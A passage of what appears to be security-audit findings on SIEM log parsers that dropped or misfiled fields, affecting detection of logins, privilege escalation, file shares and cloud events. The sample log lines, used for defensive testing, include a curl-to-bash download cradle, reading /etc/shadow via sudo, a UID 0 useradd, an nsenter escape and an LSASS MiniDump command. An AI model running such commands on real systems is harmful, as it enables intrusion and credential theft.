- **Observed:** `NXOS-authpriv-control      {"p":"cisco","cat":"authentication","lvl":"error","src":"203.0.113.9","act":"fail","msg":"pam_aaa:Authentication failed for user admin from 203.0.113.9 - dcos_sshd[12345]"}   <- no `user`
NXOS-aaa-login-fail2       {"p":"cisco","cat":"network","lvl":"error","src":"198.51.100.77","act":"fail","msg":"error: PAM: Authentication failure for illegal user oracle from 198.51.10`

### [saas-collab] ~~Salesforce: successful login is normalized as a DENY/warn — success and failure are indistinguishable~~  **[FIXED]**

- **Impact:** Two-way break. (a) Every successful Salesforce login emits action=block/level=warn, so any "Salesforce failed login" or "brute force" rule fires on 100% of normal logins and gets tuned out. (b) A real credential-stuffing burst is not separable from normal traffic on any field a rule can key on — only the free-text message differs. This is the highest-volume event type in Salesforce Event Monitoring.
- **Should be claimed by:** parseSalesforce — the status test itself is wrong, not the dispatch
- **Observed:** `SUCCESS -> {"parser":"salesforce","lvl":"warn","msg":"Login user=jdoe@contoso.com status=LOGIN_NO_ERROR","action":"block"}
FAILURE (LOGIN_STATUS=LOGIN_ERROR_INVALID_PASSWORD) -> {"parser":"salesforce","lvl":"warn","msg":"Login user=jdoe@contoso.com status=LOGIN_ERROR_INVALID_PASSWORD","action":"block"}
Every normalized field (level, action, source, category) is byte-identical between the two.`

### [saas-collab] ~~GitLab audit_json.log: the change/from/to triple is dropped — repo made public and Developer->Owner escalation both collapse to a generic "<Type> change"~~  **[FIXED]**

- **Impact:** Two of the highest-value GitLab detections become impossible. "Repository visibility changed to Public" and "member promoted to Owner/Maintainer" both normalize to the same two constant strings (`Project change` / `User change`), so a rule cannot distinguish a privilege escalation from an archive, a rename, or a description edit. It also emits a bare numeric where a name belongs (`Project=77` is actually user bob), which breaks entity pivoting and enrichment.
- **Should be claimed by:** parseGitLabAudit — needs to read change/from/to/target_details/entity_path
- **Observed:** `access_level Developer->Owner -> {"parser":"gitlab","lvl":"info","msg":"User change Project=77 by Mallory Admin","action":"User change"}
visibility Private->Public -> {"parser":"gitlab","lvl":"info","msg":"Project change Project=42 by Mallory Admin","action":"Project change"}`

### [saas-collab] ~~GitLab audit_events REST API records fail every parser and fall through to raw generic JSON — actor, action and target all lost~~  **[FIXED]**

- **Impact:** Any deployment pulling GitLab audit events via the REST API (the standard route for gitlab.com SaaS, where audit_json.log is not available) gets zero normalized fields: no user, no action, no repo, no level. Every GitLab audit rule silently matches nothing, and the events look like inert generic JSON in search. Only sourceIp survives, via generic IP scraping.
- **Should be claimed by:** parseGitLabAudit (logParsers.ts:52060) — gate must also accept obj.details.author_name
- **Observed:** `{"parser":"json","src":"json","lvl":"info","cat":"application","msg":"{\"id\":21,\"author_id\":3,...}","user":undefined,"ip":"203.0.113.5","action":undefined}
(message is the entire raw JSON blob; user and action are unset)`

### [saas-collab] ~~Box: file name is read from source.name but Box puts it in source.item_name — every file event loses its target object, and an open public link is level=info/action=allow~~  **[FIXED]**

- **Impact:** On the file-sharing service where the file IS the finding, every SHARE / DOWNLOAD / UPLOAD / DELETE arrives with no target object — you can see that jane@contoso.com shared something, never what. And because action is overwritten with allow/deny instead of the event type (unlike the Slack and Dropbox parsers, which preserve it), a rule cannot key on the share action either: an open public link to Q3-Forecast-FINAL.xlsx is field-for-field identical to a routine preview.
- **Should be claimed by:** parseBoxEvents — source.item_name and additional_details.shared_link.access must be read
- **Observed:** `SHARE -> {"parser":"box","lvl":"info","msg":"SHARE:  user=jane@contoso.com","action":"allow"}   (note the empty slot where the file name belongs)
DOWNLOAD -> {"parser":"box","lvl":"info","msg":"DOWNLOAD:  user=jane@contoso.com","action":"allow"}
FAILED_LOGIN (source is a USER object, which does have .name) -> {"parser":"box","lvl":"warn","msg":"FAILED_LOGIN: Unknown User user=mallory@evil.test","a`

### [linux-unix] ~~Syslog-forwarded sudo loses the invoking user AND the privileged command — inner re-parse override discards the auth normalization~~  **[FIXED]**

- **Impact:** parseSyslog3164 DOES produce the correct auth record (AUTH_PROGRAM_RE matches 'sudo', parseAuthLog is called, syslog3164_auth is returned). The dispatch site then throws it away: server/logParsers.ts:91027-91033 re-parses the inner message and prefers ANY result whose parserUsed is not "raw" or "syslog3164". A sudo body is nothing but k=v pairs, so kv-generic always wins. The exclusion list never included "kv-generic" (nor did it consider that the outer result was already a specialised auth parse). Result: for any host forwarding auth.log over syslog — the normal enterprise deployment — sudo privilege escalation arrives as category "general" with user NULL and action NULL. Rules like `action~"sudo:"`, `category=authentication user=<x>`, and every sudo/privilege-escalation dashboard silently see zero events from forwarded hosts while working fine on locally-read files. sshd survives (its message has no k=v, see E-3164-pri-sshd-failed → syslog3164_auth) which makes the gap invisible in spot checks.
- **Should be claimed by:** syslog3164_auth (parseSyslog3164 → parseAuthLog, server/logParsers.ts:1016)
- **Observed:** `### A-3164-pri-sudo :: {"p":"kv-generic","cat":"general","lvl":"info","msg":"alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"}

The IDENTICAL event without the <PRI> prefix parses correctly:
### B-plain-sudo :: {"p":"authlog","cat":"authentication","lvl":"info","user":"alice","action":"sudo: /usr/bin/cat /etc/shadow","host":"web01","app":"sudo"}

And the inner pa`

### [linux-unix] ~~RFC5424-forwarded Linux auth is never normalized — a failed root SSH login is field-identical to a successful publickey login~~  **[FIXED]**

- **Impact:** parseSyslog3164 (server/logParsers.ts:1016) has the AUTH_PROGRAM_RE → parseAuthLog hand-off; parseSyslog5424 (server/logParsers.ts:922-963) has no equivalent, and the dispatcher's inner re-parse cannot rescue it because the bare message 'Failed password for root from ...' has no syslog framing for parseAuthLog's regex to anchor on (it returns "raw", which the branch rejects). RFC5424 is what rsyslog emits with RSYSLOG_SyslogProtocol23Format and what syslog-ng's syslog() driver emits — the standard for TLS/relay forwarding. Every SSH brute-force, every successful root login, every sudo from such a host lands as category "syslog", level "info", user NULL, action NULL. Brute-force threshold rules (count of action=login_failed per user/IP), impossible-travel, and first-time-root-login detections all see nothing. This is the same shape as the confirmed parseAzureLog defect: failure and success become indistinguishable.
- **Should be claimed by:** parseAuthLog via an AUTH_PROGRAM_RE hand-off mirroring parseSyslog3164:1016
- **Observed:** `### 5424-sshd-failed :: {"p":"syslog5424","cat":"syslog","lvl":"info","ip":"203.0.113.77","host":"web01","app":"sshd"}
### 5424-sshd-accepted :: {"p":"syslog5424","cat":"syslog","lvl":"info","ip":"10.10.5.20","host":"web01","app":"sshd"}
### 5424-sshd-failed-with-SD :: {"p":"syslog5424","cat":"syslog","lvl":"info","ip":"203.0.113.77","host":"web01","app":"sshd"}

user, action and port are ALL abse`

### [linux-unix] ~~auditd EXECVE argv is never reconstructed, and the post-parse extractor files the attacker's command line into fields.userAgent~~  **[FIXED]**

- **Impact:** parseAuditd (server/logParsers.ts:1151-1195) parses a0/a1/a2 into its `fields` map but emits none of them; EXECVE is the record that carries the argv, so the executed command line — the single highest-value field in Linux process telemetry — is dropped from every structured field. Worse, _extractDetectionFields' user-agent fallback (server/logParsers.ts:558-561) matches any trailing quoted token containing curl/wget/python/Mozilla, so a curl-piped-to-shell download-cradle lands in fields.userAgent. That is doubly harmful: command-line rules (`fields.commandLine contains "| bash"`, LOLBin/download-cradle detections) find nothing, and user-agent rules/UEBA UA baselines are polluted with shell commands. Detection rules cannot recover this from `message` either, since matching a shell command as a UA is what caused the misfiling in the first place.
- **Observed:** `### execve-argv :: {"p":"auditd","cat":"process","lvl":"info","fields":{"userAgent":"curl -s http://198.51.100.9/x.sh | bash"}}

No user, no action, no fields.commandLine, no fields.processName. A second EXECVE whose last arg doesn't happen to look like a user agent loses the argv entirely:
### execve-useradd-uid0 :: {"p":"auditd","cat":"process","lvl":"info"}   (a0="useradd" a1="-o" a2="-u" a3="0`

## MEDIUM (23)

### [edr] ~~fields.commandLine is never populated for the prefixed key names MDE / Carbon Black / Cortex XDR actually emit — _kvMatch's `(?:\b|")` prefix can't match inside ProcessCommandLine / process_cmdline / actor_process_command_line~~  **[FIXED]**

- **Impact:** The command line is the single highest-value EDR field and it is NULL in storage for the three biggest EDR sources. server/logNormalizer.ts:528 maps fields.commandLine → the `CommandLine` alias that populates normalized_payload, so encoded-PowerShell / LOLBin / living-off-the-land rules keying on CommandLine match nothing on MDE DeviceProcessEvents, Carbon Black Cloud alerts, or Cortex XDR alerts. The MDE message compounds it: `"ProcessCreated WINWORD.EXE"` names the *initiating* parent, so powershell.exe and its -EncodedCommand payload appear in no field an analyst or rule reads.
- **Should be claimed by:** _kvMatch key list must include ProcessCommandLine / InitiatingProcessCommandLine / process_cmdline / parent_cmdline / actor_process_command_line, or the vendor parsers must pre-populate fields.commandLine
- **Observed:** `A1_mde_ProcessCommandLine → {"parserUsed":"defender","level":"info","message":"ProcessCreated WINWORD.EXE","hostname":"fin-ws-014.corp.local","user":"jsmith","action":"ProcessCreated","fields":{"fileName":"powershell.exe"}} — no commandLine, no processName, no parentProcess. Same for Carbon Black: B1_cb_process_cmdline (real key `process_cmdline`) → fields:{"processName":"powershell.exe"} only. An`

### [edr] ~~Microsoft Defender for Endpoint /api/alerts payload loses the device — parseMSDefenderXDRJson claims it on the da637… id but only reads deviceName, not computerDnsName~~  **[FIXED]**

- **Impact:** A High-severity credential-dumping (T1003.001) alert lands with no device attribution: no host to isolate, no join to the machine's other telemetry, no per-asset risk contribution. The evidence[].sha256 is also not surfaced into iocs (the post-parse IOC sweep only scans `message`, and the hash is not in the message), so threat-intel enrichment and hash pivots miss it, and `status: New` never reaches `action`.
- **Should be claimed by:** parseMSDefenderEndpoint (server/logParsers.ts:49468) or parseMSDefenderEndpointRich (45200)
- **Observed:** `E1_mde_computerDnsName_REAL → {"parserUsed":"parseMSDefenderXDRJson","source":"mdefender-xdr","level":"error","message":"Defender XDR: Suspicious credential dumping activity severity=High category=CredentialAccess MITRE=T1003.001","user":"jsmith","fields":{"fileName":"rundll32.exe","mitreTechniqueId":"T1003.001"}} — no hostname, no sourceIp, no iocs, no action.`

### [edr] ~~CrowdStrike Falcon Streaming DetectionSummaryEvent: the prevention verdict (PatternDispositionDescription) and Tactic/Technique never reach the event — parseEDRJson claims it ahead of parseCrowdStrikeFalconJson~~  **[FIXED]**

- **Impact:** Every CrowdStrike detection arrives with action undefined, so nothing distinguishes "Prevention, process killed." from a detect-only alert on an unmitigated host. Triage rules and SOAR playbooks that branch on action (blocked vs not) cannot fire, and the MITRE Tactic/Technique CrowdStrike already assigned is discarded rather than mapped into fields.mitreTechniqueId (the extractor only finds a literal T#### string, which the Streaming payload does not contain).
- **Should be claimed by:** parseCrowdStrikeFalconJson (server/logParsers.ts:48553)
- **Observed:** `cs_streaming_detect → {"parserUsed":"crowdstrike","source":"crowdstrike","level":"error","message":"Credential Theft via LSASS Memory Dump","hostname":"FIN-WS-014","user":"CORP\\jsmith","sourceIp":"10.20.30.40","iocs":["sha256:…","md5:…"],"fields":{"commandLine":"rundll32.exe …comsvcs.dll, MiniDump 624 …","fileName":"rundll32.exe","filePath":"…"}} — the result has NO `action` key and no Tactic/Tec`

### [privileged-access] ~~parseBeyondTrustJson: status "Denied" does not match /deny/, so a blocked privileged execution is level info with no action field~~  **[FIXED]**

- **Impact:** A policy-blocked privileged launch (here mimikatz.exe blocked by an EPM policy) is indexed at level info with action undefined, so it sits below any severity threshold and matches no rule filtering on action=deny/block. Denied elevations are precisely the events an EPM integration is deployed to surface. Also note `user: String(obj.user ?? obj.User ?? obj.username ?? "unknown")` — a record with no user field gets the literal string "unknown" as its principal (not undefined, and not passed through safeUser), which collapses all such events onto one synthetic entity in UEBA. (Confidence note: the {policy_name, status, user, application, source_ip, session_id} key set is the shape documented in this file's own comment above parseBeyondTrustJson, not a shape I verified against BeyondTrust output; the /deny/ vs "Denied" mismatch itself is a code-level fact independent of the input.)
- **Should be claimed by:** parseBeyondTrustJson (same parser — level/action logic is wrong, not the dispatch)
- **Observed:** `{"timestamp":"2026-06-02T12:00:00.000Z","source":"beyondtrust-pm","level":"info","category":"privileged_access","message":"BeyondTrust: Denied — policy \"Block Admin Tools\" for mimikatz.exe by CORP\\mallory","sourceIp":"198.51.100.77","user":"CORP\\mallory","parserUsed":"beyondtrust-pm-json"} — level "info" and NO action field at all, even though the message text says Denied. Verified directly: n`

### [web-proxy] ~~Cloudflare Logpush: the query string is discarded (ClientRequestURI ignored), and with URI-only field selection the request path is lost entirely; method and user agent are also dropped~~  **[FIXED]**

- **Impact:** Cloudflare is the outermost web-attack sensor and its query string is exactly where SQLi/XSS/traversal live. Every query-string detection rule silently matches nothing on Cloudflare data; UA-based scanner rules (sqlmap, nikto, curl) also never fire; and blocked WAF events land at level=info category=cdn so they do not surface as security events.
- **Observed:** `parseLogLine -> {"parserUsed":"cloudflare","level":"info","category":"cdn","sourceIp":"203.0.113.44","action":"block","message":" GET shop.example.com/product.php from 203.0.113.44","fields":{"httpStatus":403,"requestUrl":"/product.php"}}  — the SQLi payload is gone. A record that selects only ClientRequestURI is worse: {"ClientRequestURI":"/login.php?redir=%3Cscript%3Ealert(1)%3C/script%3E",...} `

### [web-proxy] ~~Apache/nginx CLF lines with '-' in the bytes field (HEAD, 304, 204, aborted requests) are not parsed as web logs at all — they fall through to the raw fallback~~  **[FIXED]**

- **Impact:** HEAD-method content/backup-file enumeration (a standard recon technique, and the exact line above), 304-heavy sessions, and aborted/malformed request floods (slowloris, request-smuggling probes, 408/400 bursts) never enter the web-log category. Any correlation rule scoped to source=webserver or category=web, and any rule keying on the normalized action/user fields, silently skips them. In the malformed-request case the HTTP method, URL and status are lost outright.
- **Should be claimed by:** parseWebAccessLog (server/logParsers.ts:1677)
- **Observed:** `parseLogLine -> {"parserUsed":"raw","source":"unknown","level":"info","category":"raw","sourceIp":"203.0.113.44","message":"<whole line>","fields":{...}}  — no action, no user, no port, source/category are unknown/raw. Same for "GET /manager/html HTTP/1.1" 401 -. The identical line with numeric bytes parses correctly: {"parserUsed":"webaccess","source":"webserver","category":"authentication","acti`

### [database] ~~PostgreSQL csvlog: FATAL authentication failures fall through to raw; LOG rows lose the db user and client IP and the statement is spliced with trailing CSV columns~~  **[FIXED]**

- **Impact:** No parser in the family CSV-splits PostgreSQL csvlog, which is the standard non-stderr log_destination and the one most managed/hardened deployments use. Failed PG logins (FATAL 28P01) land as source="unknown" category="raw" with no user — so PG brute force is invisible to any rule scoped to category=database or keyed on the account being attacked. Successful statement rows are claimed by parsePostgreSQLAudit (server/logParsers.ts:41423) via a naive /STATEMENT:\s+(.{0,200})/ grab (line 41465) that runs past the closing quote and appends the remaining CSV columns to the statement, while emitting an empty user and no client IP. Note the ordering effect: the stderr form of the same events is claimed earlier by parseDatabaseLog (line 2877, dispatch step 18), so parsePostgreSQLAudit only ever sees the shapes it handles worst.
- **Should be claimed by:** a csvlog-aware PostgreSQL parser using parseCsvLine on the 23-column layout
- **Observed:** `FATAL auth failure row:
  -> {"parserUsed":"raw","source":"unknown","level":"error","category":"raw","sourceIp":"203.0.113.55","message":"<entire csv row>"}   (no user, no action, not category=database)

LOG statement row (user_name="appuser", connection_from="10.0.3.14:54321"):
  -> {"parserUsed":"postgresql-audit","source":"postgresql","level":"info","category":"database","action":"allow","messa`

### [database] ~~MongoDB failed authentication drops the targeted account — two different sprayed usernames produce identical events~~  **[FIXED]**

- **Impact:** parseMongoDB's audit branch reads `obj.users?.[0]?.user` (server/logParsers.ts:3914), but on a FAILED authenticate MongoDB emits `users: []` — the attempted account is in `param.user`. So every failed Mongo auth normalizes with an empty user and the message degrades to "authenticate on " (param.ns is also absent on auth records). Password spraying against MongoDB is detectable only as an IP-level volume anomaly; per-account lockout/spray rules, and any 'which privileged account was targeted' triage, get nothing. Failure severity itself survives (result!==0 -> warn), so this is a lost-field defect rather than a missed event.
- **Should be claimed by:** parseMongoDB, falling back to obj.param.user when obj.users is empty
- **Observed:** `param.user="admin"     -> {"parserUsed":"mongodb","source":"mongodb","level":"warn","category":"database","sourceIp":"203.0.113.55","message":"authenticate on "}
param.user="backupsvc" -> {"parserUsed":"mongodb","source":"mongodb","level":"warn","category":"database","sourceIp":"203.0.113.55","message":"authenticate on "}
(user field absent in both; the two spray attempts are indistinguishable)`

### [mail-dlp] ~~The native Proofpoint TAP SIEM API response envelope ({queryEndTime, messagesBlocked:[...]}) falls all the way through to the generic JSON parser — every email field is lost~~  **[FIXED]**

- **Impact:** A shipper that POSTs the TAP SIEM API response verbatim (the documented, most common integration) gets zero email telemetry: sender, all recipients, subject, senderIP, malware verdict and attachment hashes are stored only as an opaque message string under category "application". No phishing/malware-delivery rule can match. Note this is the complementary failure mode to the previous finding — per-message splitting hits parseProofpoint's field loss, envelope forwarding hits total loss.
- **Should be claimed by:** parseProofpointTAPJson (server/logParsers.ts:47157) — its recursive call needs to bypass the top-level threatType/classification gate
- **Observed:** `parseLogLine → {"p":"json","lvl":"info","cat":"application","ts":"2026-07-30T22:00:00.000Z","msg":"{\"queryEndTime\":\"2026-07-30T22:00:00Z\",\"messagesBlocked\":[{\"GUID\":..."} — no user, no action, no sourceIp, category "application".`

### [container-k8s] ~~Falco k8s_audit-plugin alerts lose the actor entirely: ka.user.name / ka.target.namespace are never read, and parseSysdigSecure (which does read them) is unreachable~~  **[FIXED]**

- **Impact:** Falco's k8saudit ruleset (Create Privileged Pod, Attach/Exec Pod, Create HostNetwork Pod, K8s Secret Get Successfully, ClusterRole With Wildcard Created) is the primary k8s runtime detection source. Every one of those alerts is stored with no actor and no namespace — you get 'a privileged pod was created somewhere by someone'. The alert cannot be pivoted to an identity, joined to the audit trail, or scoped to a namespace.
- **Should be claimed by:** parseSysdigSecure (defined 50629, dispatched 57748) — reads ka.user.name / ka.source_ip
- **Observed:** `parseLogLine -> {"source":"falco","level":"error","category":"container_security","message":"[Create Privileged Pod] 14:14:00.000000000: Critical Pod started with privileged container","parserUsed":"falco","fields":{"mitreTechniqueId":"T1610"}} — no `user`, no `hostname`, no namespace, no pod name. output_fields was deliberately placed FIRST so the whole block sits inside the 500-char rawLine wind`

### [container-k8s] ~~Falco: `hostname` is set to the container name (node identity discarded), and container.id / k8s.ns.name / k8s.pod.name / proc.cmdline are never surfaced~~  **[FIXED]**

- **Impact:** Asset correlation and UEBA bind Falco alerts to a host named after a container, so per-node baselining and host-based joins are wrong. Container id, pod and namespace — the three identifiers needed to answer 'which workload' and to contain it — are absent from every Falco alert, and the command line (the field a shell/escape rule keys on) is only present by accident of JSON key ordering.
- **Observed:** `parseLogLine -> {"source":"falco","level":"error","message":"[Namespace escape nsenter] 14:30:00.000000000: Critical Namespace escape via nsenter","user":"root","hostname":"payments","parserUsed":"falco","fields":{"commandLine":"nsenter -t 1 -m -u -i -n /bin/bash","mitreTechniqueId":"T1611"}}. `hostname` is "payments" (output_fields["container.name"]) while the real node `ip-10-42-7-19.ec2.interna`

### [container-k8s] ~~Falco: the remote endpoint of an outbound connection (fd.sip / fd.rip) is never mapped to destinationIp~~  **[FIXED]**

- **Impact:** Falco's C2 / unexpected-outbound-connection rules are the container network-detection workhorse, and threat-intel enrichment plus egress-blocklist correlation key on destinationIp. With destinationIp never populated, no IOC match, no egress rule and no destination-based hunting query can fire on a Falco alert.
- **Observed:** `parseLogLine -> {"source":"falco","level":"warn","message":"[Unexpected outbound connection destination] 14:12:09.410221000: Warning Unexpected outbound connection destination (connection=10.42.9.5:44122->45.77.12.9:443 lport=44122 rport=443 fd_type=ipv4 fd_proto=tcp evt_type=connect user=root process=curl container_id=c1d2e3f40506 container_name=api k8","sourceIp":"10.42.9.5","user":"root","hostn`

### [cloud-aws] ~~GuardDuty DNS_REQUEST / PORT_PROBE findings drop the malicious indicator and report the VICTIM's own IP as sourceIp~~  **[FIXED]**

- **Impact:** For the two GuardDuty families whose entire value is the remote indicator — DNS-based C2 (Backdoor:EC2/C&CActivity.B!DNS, Trojan:EC2/DNSDataExfiltration) and crypto-mining (CryptoCurrency:EC2/BitcoinTool.B!DNS) — the alert carries zero actionable indicator: no domain in message, no iocs entry, so IOC enrichment, threat-intel matching and domain-pivot hunts all get nothing. Worse, the sourceIp that IS populated is the organisation's own EC2 public IP, so IP-based correlation, watchlists, threshold rules grouped by sourceIp, and UEBA attribute the attack to the victim asset. Same inversion on Recon PORT_PROBE findings, where the scanning host is discarded.
- **Observed:** `parser=guardduty source=guardduty level=error cat=cloud_threat
    user=undefined srcIp="54.44.33.22" dstIp=undefined port=undefined action="DNS_REQUEST" host="i-66666666" iocs=undefined
    msg="EC2 instance i-66666666 is querying a domain name associated with a known command and control server. — ..."

The C2 domain "c2.evil-domain.ru" is absent from message, iocs, and every field. srcIp 54.44.3`

### [cloud-aws] ~~CloudTrail drops the TARGET principal of IAM mutation events (CreateUser / CreateAccessKey / AttachUserPolicy) — parseAWSIAMJson is structurally unreachable~~  **[FIXED]**

- **Impact:** Three shipped cloud rules fire with no indication of WHO was created/escalated/keyed: cloudDetectionRules.ts cloud-aws-002 "AWS IAM User Created", cloud-aws-003 "AWS IAM Policy Attached" (severity high), cloud-aws-016 "AWS Access Key Created". A responder sees "CreateAccessKey by <role session>" and cannot tell whether the key was minted for the caller or planted on a different, higher-privileged identity — the standard persistence detection "access key created for another user" (T1098.001) is not expressible. Same for backdoor account creation (T1136.003) and privilege escalation targets.
- **Should be claimed by:** parseAWSIAMJson (server/logParsers.ts:36426) — carries requestParameters.userName/roleName into user and message
- **Observed:** `parser=cloudtrail source=iam.amazonaws.com level=info cat=authentication
    user="arn:aws:sts::123456789012:assumed-role/AdminRole/i-0abcd1234ef567890" action="CreateAccessKey" host="123456789012"
    msg="CreateAccessKey by arn:aws:sts::123456789012:assumed-role/AdminRole/i-0abcd1234ef567890 "

"svc-backup" appears nowhere. Same for the sibling events:
  CreateUser (requestParameters.userName="b`

### [cloud-gcp-oci] ~~GCP Firewall Rules Logging: DENIED and ALLOWED normalize to byte-identical events; disposition and rule name discarded~~  **[FIXED]**

- **Impact:** GCP firewall DENY events — the primary signal for external scanning, blocked lateral movement, and exfiltration attempts against a VPC — are indistinguishable from permitted traffic. `action` is undefined and level is info for both, so any rule keyed on action=blocked/deny or on a warn-level firewall event is inert across the whole GCP firewall stream. The firewall rule that fired (deny-all-ingress, source_range 0.0.0.0/0) and the targeted VM (bastion-01) are dropped entirely, so an operator cannot tell which control caught the traffic or what it was aimed at. Same shape also degrades genuine VPC Flow Logs (compute.googleapis.com%2Fvpc_flows): protocol and action are lost because the specialist never runs.
- **Should be claimed by:** parseGCPVPCFlowJson (server/logParsers.ts:36793, dispatch :56364)
- **Observed:** `=== gcp-fwlog-DENIED
{"parser":"gcp","source":"gcp","level":"info","category":"cloud","sourceIp":"203.0.113.55","destinationIp":"10.128.0.7","port":22,"message":"vpc-flow 203.0.113.55:44321 -> 10.128.0.7:22 proto=6"}
=== gcp-fwlog-ALLOWED
{"parser":"gcp","source":"gcp","level":"info","category":"cloud","sourceIp":"203.0.113.55","destinationIp":"10.128.0.7","port":22,"message":"vpc-flow 203.0.113.5`

### [cloud-gcp-oci] ~~Alibaba ActionTrail JSON is claimed by parseCloudTrail, which drops the caller IP on a field-name casing mismatch~~  **[FIXED]**

- **Impact:** The caller IP is dropped from the whole Alibaba ActionTrail stream, including the two events that matter most: RAM CreateAccessKey (persistence via new long-lived credentials) and DeleteTrail (audit-log tampering). Without sourceIp there is no geo/ASN enrichment, no threat-intel match, no impossible-travel or per-IP brute-force correlation, and no way to pivot from an alert to everything else that IP touched. The events are also filed under parserUsed="cloudtrail", so Alibaba activity is attributed to AWS in any parser- or provider-based breakdown.
- **Should be claimed by:** an Alibaba ActionTrail JSON parser (none exists), or parseCloudTrail reading obj.sourceIPAddress ?? obj.sourceIpAddress
- **Observed:** `=== alibaba-actiontrail-ok
{"parser":"cloudtrail","source":"actiontrail.aliyuncs.com","level":"info","category":"authentication","action":"CreateAccessKey","user":"ops-admin","message":"CreateAccessKey by ops-admin "}
=== alibaba-actiontrail-denied
{"parser":"cloudtrail","source":"actiontrail.aliyuncs.com","level":"warn","category":"cloud","action":"DeleteTrail","user":"contractor","message":"Dele`

### [netflow-ids] ~~Vectra Detect: destination IP/port dropped — the parser reads only top-level dst_ip, but the API carries destinations in grouped_details[].dst_ips/dst_ports~~  **[FIXED]**

- **Impact:** parseVectra (logParsers.ts:52444) reads `destinationIp: safeIp(obj.dst_ip)` at logParsers.ts:52457; the Vectra Detect v2 detection object exposes destinations only under grouped_details[].dst_ips / dst_ports. For the detection classes where Vectra matters most — Hidden HTTPS/DNS Tunnel, External Remote Access, Data Smuggler, Suspicious Admin — the external destination is the pivot IOC and the thing threat-intel enrichment, blocklisting, and "who did this host talk to" queries key on. It never lands in a structured field and does not even appear in the message text, so a regex fallback cannot recover it either. Bytes sent/received (the exfil-volume signal) are likewise dropped.
- **Should be claimed by:** parseVectra, reading grouped_details[].dst_ips/dst_ports
- **Observed:** `{"parserUsed":"vectra","source":"vectra-ai","level":"error","category":"network_detection","message":"[T:95/C:90] Hidden HTTPS Tunnel src=10.4.2.15 dst=","sourceIp":"10.4.2.15","timestamp":"2026-06-02T20:00:00.000Z"} — destinationIp absent, port absent, message ends with a bare "dst=".

Control with a synthetic top-level dst_ip -> {"message":"[T:95/C:90] Hidden HTTPS Tunnel src=10.4.2.15 dst=203.0`

### [vpn-network] ~~Cisco ASA: username dropped on the 'User authentication failed' (611102) and VPN session-disconnect (113019) messages~~  **[FIXED]**

- **Impact:** parseCiscoSyslog's user chain (server/logParsers.ts:1813-1816) covers `User <x>`, `[user: x]`, `user = x`, and `by x on console|vty|tty`. It does not cover ASA's `Uname: x` (611101/611102) or `Username = x` (113019/113005 variants) — note `\buser\s*=\s*` cannot match inside the word 'Username'. 611102 is ASA's generic 'User authentication failed' message (device and WebVPN auth), so failed-login-by-user counting on ASA is silently lossy; 113019 is the VPN session-teardown record carrying Duration/Bytes xmt/Bytes rcv, so VPN data-exfil-volume rules lose the user they must pivot on.
- **Observed:** `ASA-611102-auth-failed     {"p":"cisco","cat":"network","lvl":"info","src":"198.51.100.77","act":"fail","msg":"User authentication failed: Ip address: 198.51.100.77, Uname: jsmith"}   <- no `user`
ASA-611101-auth-ok         {"p":"cisco",...,"src":"203.0.113.45","msg":"User authentication succeeded: Ip address: 203.0.113.45, Uname: jsmith"}   <- no `user`
ASA-113019-disconnect      {"p":"cisco","ca`

### [vpn-network] ~~Fortinet SSL-VPN and IPsec events are categorized "system", not vpn/authentication~~  **[FIXED]**

- **Impact:** FORTINET_CATEGORIES (server/logParsers.ts:1866-1879) has no "vpn" key, so `FORTINET_CATEGORIES[subtype] || FORTINET_CATEGORIES[type]` (line 1915) falls back to type="event" -> "system". FortiGate is one of the highest-volume SSL-VPN fleets, and every one of its tunnel-up / tunnel-down / ssl-login-fail records is filed as routine system noise. Any correlation rule, dashboard, or UEBA feature scoped to category in (vpn, authentication) silently excludes the entire Fortinet SSL-VPN estate — including a brute force against `administrator` at level=alert, which shows up under "system".
- **Observed:** `FGT-subtype-sslvpn-user    {"p":"fortinet-fortigate","cat":"system","lvl":"error","src":"198.51.100.77","user":"administrator","act":"ssl-login-fail",...}
FGT-sslvpn-tunnel-up       {"p":"fortinet-fortigate","cat":"system",...,"act":"tunnel-up"}
FGT-sslvpn-tunnel-down     {"p":"fortinet-fortigate","cat":"system",...,"act":"tunnel-down"}
FGT-ipsec-xauth            {"p":"fortinet-fortigate","cat":"s`

### [saas-collab] ~~SharePoint/OneDrive external-share audit is claimed by parseOffice365; parseSharePointAudit is structurally unreachable and the shared file + external recipient are dropped~~  **[FIXED]**

- **Impact:** The exfiltration signal is gutted. The anonymous/public link event keeps only the actor and the operation name — the FILE that was exposed (ObjectId / SourceFileName), the SITE, and the external recipient (TargetUserOrGroupName=mallory@evil.test) are all discarded, and the event is emitted at level info in category=authentication so it does not surface as a data-access alert. A rule keying on "anonymous link to a file in /sites/Finance" or on the guest recipient cannot fire; analysts cannot tell which document left the tenant.
- **Should be claimed by:** parseSharePointAudit (logParsers.ts:48083, dispatched at 56137)
- **Observed:** `{"parser":"office365","src":"o365-sharepoint","lvl":"info","cat":"authentication","msg":"AnonymousLinkCreated by jdoe@contoso.com","user":"jdoe@contoso.com","ip":"203.0.113.44","action":"AnonymousLinkCreated"}
Same for OneDrive: {"parser":"office365","src":"o365-onedrive","lvl":"info","cat":"cloud","msg":"FileDownloaded by jdoe@contoso.com"} — ObjectId customer-list.csv absent.`

### [linux-unix] ~~parseAuditd steals every SELinux AVC line from parseSELinuxAVC — denial verdict, comm and security contexts all dropped~~  **[FIXED]**

- **Impact:** Dispatch is source-ordered: parseAuditd is dispatch step 10 (gate `/^type=\w+\s+msg=audit/` at server/logParsers.ts:91145) and parseSELinuxAVC is step 230 (server/logParsers.ts:92704). Native /var/log/audit/audit.log lines start with `type=AVC msg=audit(`, so parseAuditd claims 100% of them and parseSELinuxAVC is structurally unreachable for the primary AVC source. parseAuditd emits action=undefined (no op= in an AVC record, and isExec is false so the exe fallback doesn't fire either), so `action=deny` / `action=block` rules never match an SELinux denial. Note also that a granted AVC is stamped level "warn" identically to a denial. The confining process (comm="nginx") and the target type (tcontext=...shadow_t) — the two fields any SELinux-denial rule keys on — are dropped. The `node=`-prefixed variant behaving differently proves the same event is normalized two incompatible ways depending only on transport.
- **Should be claimed by:** selinux-avc (parseSELinuxAVC, server/logParsers.ts:41946 — dispatch step 230, line 92704)
- **Observed:** `### avc-denied-shadow :: {"p":"auditd","cat":"audit","lvl":"warn"}
### avc-denied-exec   :: {"p":"auditd","cat":"audit","lvl":"warn"}
### avc-granted       :: {"p":"auditd","cat":"audit","lvl":"warn"}

action, user, comm, scontext/tcontext are ALL absent. The byte-identical record with a `node=` prefix (remote audispd forwarding) escapes the auditd gate and reaches the right parser:
### avc-denied`

